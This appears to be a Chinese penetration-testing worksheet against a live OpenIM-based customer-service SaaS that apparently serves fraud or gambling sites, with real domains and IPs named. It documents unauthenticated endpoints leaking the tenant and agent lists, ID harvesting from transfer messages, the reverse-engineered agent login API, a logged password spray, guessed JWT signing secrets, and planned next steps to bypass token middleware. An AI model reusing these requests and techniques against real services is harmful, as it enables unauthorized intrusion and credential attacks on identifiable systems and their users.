# 客服 SaaS 租户/坐席实测全表 — tyyxj431 / 中国梦 2026-11

## 拓扑

```
cdn.tyyxj431.com            H5 会员盘，PHP 7.3 + ThinkPHP，/api/{ctrl}/{action}
  └─ 客服 SaaS  cvsqxemu.nzxwqk.com   ┐ 同一 Go 后端，两个公网入口
                z49eavq6.tjwlk.com   ┘
       └─ chat.meetingme.xyz          18.166.0.36 (AWS HK)，同一套「全球通」客户端
```

三个域名逐字节一致（`/admin` 404 5156B、`/api/admin/login` 404 68B、`/api/user/get_users` 401 71B）
⇒ 一套源码、一个后端，只是 CDN 域名不同。**别把三个域名当三个目标重复测。**

## 漏鉴权的两条（本轮全部收获都在这）

```
POST /customer-api/agent/list    {"pagination":{"pageNumber":1,"showNumber":200}}
POST /customer-api/position/list {"pagination":{"pageNumber":1,"showNumber":200}}
```

带 `temp_*` 访客 JWT 直接 `errCode:0`。同级其余接口全部拒：

| 端点 | 结果 |
|---|---|
| `/customer-api/agent/info` | 1001「user id not agent」/ 1002「ownerUserID ...=MISSING」（4 种参数写法都不行）|
| `/customer-api/agent/set_status` | 1002 `ownerUserID, =MISSING` |
| `/customer-api/conversation/list` | 1001 `user id must begin with agent id` |
| `/customer-api/conversation/count` | 同上 |
| `/customer-api/admin/info` | 1002 `user temp_xxx is not admin userID` |
| `/customer-api/position/create` | 1002 `not admin userID` |
| `/customer-api/quick_replies/position/list` | 1502 `invalid user id` |
| `/customer-api/reply_template/groups/get` | 1002 `ownerUserID, =MISSING` |
| `/customer-api/organization/*`、`/marketing/*`、`/user/find/full` | 404（不挂这个前缀）|

**整片前缀只漏 2 条，但这两条正好是「谁在用这套 SaaS」。**

## 18 岗位 = 18 个盘口（2026-11-12 快照）

| positionID | positionName | | positionID | positionName |
|---|---|---|---|---|
| default | 內部測試 | | zhzgkf | 智慧中国 |
| kk-kf | 可酷 | | htkf | 宏图 |
| ztkf | 智天 | | a05a87c8-bf6f-4983-a417-17179b9be6f2 | 云联 |
| zckf | 中慈 | | ylkf | 云联客服 |
| szkf | 神州 | | cxkf | 慈心 |
| zgmkf | 中国梦 | | yjkf | 云济 |
| hqkf | 环球 | | jykf | 建元 |
| mckf | 民藏 | | hfkf | 汇付天下 |
| njkf | 农界 | | | |
| ymkf | 悦目 | | | |

字段：`positionID / positionName / status / createTime`，`status:0` = 启用。

## 17 坐席（字段全集）

`userID / name / nickname / faceURL / positionID / status / createTime / maxProcessing /
enable / serviceStartTime / serviceEndTime / startMsg`

样例：
```
agent_6161526545  name=客服1  nickname=梦梦        pos=zgmkf   status=1  maxProcessing=99
agent_4169312775  name=''     nickname=內部測試坐席   pos=default
agent_9600180118  name=''     nickname=可酷音乐在线客服  pos=kk-kf   status=3
agent_8214095640  name=''     nickname=汇付天下客服    pos=hfkf    status=1
```

- `name` = 坐席登录账号，`nickname` = 显示名；**没有手机号字段**
- `name` 撞名严重（多个「汇付天下客服」），拿它当 account 试密会互相污染
- `status`：0 离线 / 1 在线 / 2-3 忙碌或小休（不同部署语义略异，以 `enable` 为准）

## 坐席 userID 不靠枚举：转接消息白送

```json
{"customType":1001,"data":{"data":{"fromAgentID":"chatbot_1450323233",
 "toAgentID":"agent_6161526545"},"text":"Transferring you to another agent, please wait...","type":10}}
```

打 `/api/user/get_users_info` 得昵称 + 头像：
```
{"userID":"agent_6161526545","nickname":"梦梦",
 "faceURL":"http://z49eavq6.tjwlk.com/object/agent_6161526545/1793599133162jpg"}
```

读自己会话：`POST /api/msg/search_msg {userID, conversationID, pageNumber, showNumber}`。
三个接口参数名各不相同：`get_all_conversations` 要 `ownerUserID`、
`get_joined_group_list` 要 `fromUserID`、`search_msg` 要 `userID`。

## faceURL → 代理端控制台

```
GET http://z49eavq6.tjwlk.com/object/agent_6161526545/1793599133162jpg
  → 302 Location: /customer-agent/#/login?agent=1
GET http://z49eavq6.tjwlk.com/customer-agent/  → 200 855B  <title>全球通</title>
```

实现是 OpenIM 企业版 `ThirdApi.ObjectRedirect()`，404 页吐出
`/data/jenkins/kefu/src/open-im-server-enterprise/pkg/protocol/third/third_grpc.pb.go`、
`openimsdk/tools@v0.0.50-alpha.103`。

技术栈：Vue3 + Pinia + OpenIM SDK + LiveKit + WASM。
chunk：`index-7ab514b3.js`(1.3MB) / `login-b59bb934.js`(2KB) / `index-ff312bc2.js`(6KB)。

## 代理端 API 契约（从 `Tt.post` / `Ye` 调用抄出）

```
/agent/{info,list,set_status,transferred}
/conversation/{list,count,customer_profile,customer_block,assist_reply,peer_read,
               position_list,position_messages,internal_notes/create,internal_notes/list}
/marketing/{dashboard,merchants,start,target/search,transfer}
/organization/{info,department/child,user/department}
/user/{find/full,search/full,search/organization/full,update,stop_consultation,
       activity/last,activity/touch}
/quick_replies/position/{create,delete,list}
/reply_template/{groups,items}/get
```

`/marketing/merchants` + `/organization/department/child` + `/user/search/organization/full`
= 「商户 + 组织架构 + 全站用户」三件套，是这一层真正的目标。

客户端配置可被 localStorage 覆盖（`fo("apiUrl", default, "api")`）：
`apiUrl=https://chat.meetingme.xyz/api`、`wsUrl=wss://chat.meetingme.xyz/msg_gateway`、
`chatUrl=.../chat`。

## 真实登录端点（`login-b59bb934.js` 反混淆原文）

```js
const o = ["localhost","127.0.0.1"].includes(location.hostname)
        ? "http://127.0.0.1:18001"
        : `${location.origin}/customer-api`;
const s = await p.post(`${o}/agent/login`, {...t, platformID:5},
        {timeout:15000, headers:{operationID: d(), "Content-Type":"application/json"}});
if (s.data?.errCode === 1002) throw new Error("账号或密码错误，或坐席已停用");
```

即 `POST <origin>/customer-api/agent/login  {account, password: md5(明文), platformID:5}`。
`operationID` 是 `crypto.randomUUID()`（`gl()`），但实测传 `op1` 也能过 —— 服务端不校验格式。
`/customer-api/admin/login` 同样存在（`admin/*` 下只有 `login` 和 `info` 两条真路由）。

定向试密：11 个 `name` × 7 个弱口令（`123456/888888/111111/520520/abc123/admin123/123456789`，MD5）
= 49 次全灭 ⇒ 停手，不要转大字典。

## `conversation/list` 的封死点

- 传 `userID` → `1001 user id must begin with agent id`
- 传 `ownerUserID` → `1002 ownerUserID, agent_xxx=MISSING`

校验是 `HasPrefix(你传的 userID, token 里的 userID)`。访客 token 的 UID 是 `temp_*`，
`agent_*` 永远不以 `temp_` 开头 ⇒ **参数名换到天亮也过不去**，需要真 agent token。
（`MISSING` 只表示该坐席没有活跃会话记录，不是权限结论。）

## 主体侧写

- `tjwlk.com` = 重庆芳霖祁科技有限公司，`渝ICP备2025074039号-8`，A 记录 `139.9.188.33`
  —— 和 `tyyxj431.com` / `www` 同一台机器、同一张停放页
- `chat.meetingme.xyz` = 同一套「全球通」客户端，`/api/*` 全段要 `operationID`+`token`，
  连 `/api/account/login` 都回 `header must have token` ⇒ tokenPolicy 白名单与真实路由前缀不匹配
- JWT 自签 `openIM123`/`openim123`/`tuoyun`/`TUOYUN` 全灭，回 `1505 signature is invalid`

## 下一刀

1. `quick_replies/position/list` 回 `1502 invalid user id` 而不是 1002 —— 这是「要 token 但 token 无效」，
   与 `agent/list` 的「完全不看 token」不是一回事，值得换 token 形态再试。
2. 18 个租户 → 反查其余 17 个盘口的落地页域名（每个都是同形态 H5 + 同一套 KYC 面）。
3. `chat.meetingme.xyz` 的 tokenPolicy 配错 ⇒ 一定存在一条绕过中间件的路径，
   在 bundle 里搜 `account/` 之外的白名单候选，而不是继续猜 `/api/account/login` 的路径变体。
